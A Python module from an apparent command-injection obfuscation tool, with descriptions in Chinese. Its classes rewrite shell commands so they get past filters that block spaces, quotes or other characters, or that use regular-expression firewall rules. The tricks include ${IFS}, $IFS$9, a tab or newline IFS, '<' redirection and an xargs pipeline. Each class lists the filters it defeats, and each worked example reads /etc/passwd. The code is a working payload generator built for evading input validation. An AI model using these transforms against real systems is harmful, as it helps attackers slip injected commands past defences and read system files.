"""Category D — space bypass techniques."""

from __future__ import annotations

from .base import ObfuscationError, Obfuscator
from .helpers import (
    ALL_SHELLS,
    BASH_ZSH,
    STRICT_WORD_RE,
    STDIN_EQUIVALENT_READERS,
    ensure_no_heredoc,
    lex_shell,
    replace_unquoted_spaces_preserving_assignments,
    require_nonempty,
    simple_two_word_command,
)

CATEGORY = "空格绕过类"


class SpaceIfsBraces(Obfuscator):
    id = "space_ifs_braces"
    name = "${IFS} 替代空格"
    category = CATEGORY
    description = "把未加引号的空格替换为 ${IFS}，参数展开后仍产生字段分隔。"
    principle = "IFS 默认包含空格/Tab/换行；未加引号的 ${IFS} 展开参与分词，所以 cat${IFS}/etc/passwd 等价。"
    example = "cat${IFS}/etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "space_filtered",
        "tab_filtered",
        "semicolon_filtered",
        "pipe_filtered",
        "ampersand_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dot_filtered",
        "digits_filtered",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "引号内的空格不会被替换，仍可能被字面过滤；${IFS} 自身包含 $ 与 {}。IFS 被修改或环境异常时会失败。"
    avoid_when = ["dollar_filtered", "brace_filtered"]
    recommend_ranks = {"space_filtered": 1, "tab_filtered": 1, "length_limit": 7}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        ensure_no_heredoc(command)
        return replace_unquoted_spaces_preserving_assignments(command, "${IFS}")


class SpaceIfsDollar9(Obfuscator):
    id = "space_ifs_dollar9"
    name = "$IFS$9 替代空格"
    category = CATEGORY
    description = "把未加引号的空格替换为 $IFS$9，$9 为空位置参数时只留下 IFS 分词。"
    principle = "避免输出 ${...} 形式；$IFS 展开为分隔符，$9 展开为空。"
    example = "cat$IFS$9/etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "space_filtered",
        "tab_filtered",
        "semicolon_filtered",
        "pipe_filtered",
        "ampersand_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "依赖 $9 为空：在设置了第 9 个位置参数的脚本中会插入额外内容。IFS 被修改时不等价。"
    avoid_when = ["dollar_filtered", "digits_filtered"]
    recommend_ranks = {"space_filtered": 2, "tab_filtered": 2, "length_limit": 2, "brace_filtered": 1}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        ensure_no_heredoc(command)
        return replace_unquoted_spaces_preserving_assignments(command, "$IFS$9")


class SpaceAnsiTab(Obfuscator):
    id = "space_tab_ansi"
    name = "$'\\t' 制表符 IFS"
    category = CATEGORY
    description = "先把 IFS 设为 $'\\t'，再用 ${IFS} 替换未加引号的空格。"
    principle = "输出中无字面空格；运行时 IFS 是真正的 Tab，未加引号的 ${IFS} 产生字段分隔，且不会与后续字母粘连成变量名。"
    example = "IFS=$'\\t';cat${IFS}/etc/passwd"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "space_filtered",
        "tab_filtered",
        "ampersand_filtered",
        "double_quote_filtered",
        "regex_waf",
    ]
    requires = []
    risk_note = "会修改当前 Shell 的 IFS（后续命令仍受影响），建议在子 Shell 中运行；$'...' 不是 sh/dash 语法。引用内的空格不会被替换。"
    avoid_when = ["dollar_filtered", "backslash_filtered", "semicolon_filtered", "brace_filtered"]
    recommend_ranks = {"space_filtered": 3, "tab_filtered": 3}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        ensure_no_heredoc(command)
        replaced = replace_unquoted_spaces_preserving_assignments(command, "${IFS}")
        if replaced == command:
            return command
        return "IFS=$'\\t';" + replaced


class SpaceAnsiNewline(Obfuscator):
    id = "space_newline_ansi"
    name = "$'\\n' 换行 IFS"
    category = CATEGORY
    description = "先把 IFS 设为 $'\\n'，再用 ${IFS} 替换空格；输出中不出现真实换行或空格分隔。"
    principle = "借 ANSI-C 引用在运行时得到换行字符，并用未加引号的 ${IFS} 分词。"
    example = "IFS=$'\\n';cat${IFS}/etc/passwd"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "space_filtered",
        "tab_filtered",
        "ampersand_filtered",
        "double_quote_filtered",
        "regex_waf",
    ]
    requires = []
    risk_note = "会修改当前 Shell 的 IFS；$'...' 不是 sh/dash 语法；引号内空格不会被替换。"
    avoid_when = ["dollar_filtered", "backslash_filtered", "semicolon_filtered", "newline_filtered", "brace_filtered"]
    recommend_ranks = {"space_filtered": 8, "tab_filtered": 8}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        ensure_no_heredoc(command)
        replaced = replace_unquoted_spaces_preserving_assignments(command, "${IFS}")
        if replaced == command:
            return command
        return "IFS=$'\\n';" + replaced


class SpaceRedirect(Obfuscator):
    id = "space_redirect"
    name = "< 重定向替代空格"
    category = CATEGORY
    description = "对单个文件读取命令，把唯一的文件参数改成标准输入重定向，如 cat</etc/passwd。"
    principle = "重定向符号紧贴命令与文件名，不依赖空格；Shell 在解析时识别 <。"
    example = "cat</etc/passwd"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "space_filtered",
        "tab_filtered",
        "semicolon_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "digits_filtered",
        "uppercase_filtered",
        "path_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = []
    risk_note = "仅对 cat/tac/rev/sort/uniq/nl/base64/base32/xxd 这类「文件参数 vs 标准输入」输出一致的简单单参数命令自动应用；仅当命令名和文件参数均为裸词时成立。"
    avoid_when = ["pipe_filtered"]
    recommend_ranks = {"space_filtered": 5, "tab_filtered": 5, "length_limit": 8}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        ensure_no_heredoc(command)
        pair = simple_two_word_command(command)
        if pair is None:
            raise ObfuscationError(
                "该技术只支持「读取命令 + 单个文件参数」的简单命令（如 cat /etc/passwd）。"
            )
        cmd, arg = pair
        base_cmd = cmd.rsplit("/", 1)[-1]
        if base_cmd not in STDIN_EQUIVALENT_READERS:
            raise ObfuscationError(
                f"< 重定向与文件参数并非对所有命令等价；当前命令 {base_cmd!r} 不在安全集合中。"
            )
        if arg.startswith("-"):
            raise ObfuscationError("文件参数不能以 - 开头（可能是选项）。")
        return f"{cmd}<{arg}"


class SpaceXargs(Obfuscator):
    id = "space_xargs"
    name = "xargs 参数传递"
    category = CATEGORY
    description = "把参数经 printf 写入管道，再由 xargs 作为参数交给原命令；空格全部用 ${IFS} 表示。"
    principle = "用 xargs 重新组装参数列表，避免 command arg1 arg2 的空格布局，同时让命令名与参数分处管道两侧。"
    example = "printf${IFS}'%s\\n'${IFS}/etc/passwd|xargs${IFS}cat"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "space_filtered",
        "tab_filtered",
        "ampersand_filtered",
        "double_quote_filtered",
        "digits_filtered",
        "path_blacklist",
        "length_limit",
        "regex_waf",
    ]
    requires = ["printf", "xargs"]
    risk_note = "仅支持由裸词组成的简单命令；含空格/引号的参数、通配符、重定向、赋值或管道时不适用。xargs 可能分批调用命令，且会重新分词。"
    avoid_when = ["dollar_filtered", "brace_filtered", "single_quote_filtered", "quotes_filtered", "backslash_filtered"]
    recommend_ranks = {"space_filtered": 6, "tab_filtered": 6}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        ensure_no_heredoc(command)
        tokens = lex_shell(command)
        words: list[str] = []
        for token in tokens:
            if token.kind == "space":
                continue
            if token.kind != "word" or not STRICT_WORD_RE.fullmatch(token.text):
                raise ObfuscationError(
                    "xargs 重写只支持由裸词构成的简单命令（不含引号、变量、通配符、重定向或管道）。"
                )
            words.append(token.text)
        if len(words) < 2:
            raise ObfuscationError("xargs 重写至少需要一个命令词和一个参数。")
        cmd, args = words[0], words[1:]
        joined_args = "${IFS}".join(args)
        return (
            "printf${IFS}'%s\\n'${IFS}" + joined_args + "|xargs${IFS}" + cmd
        )
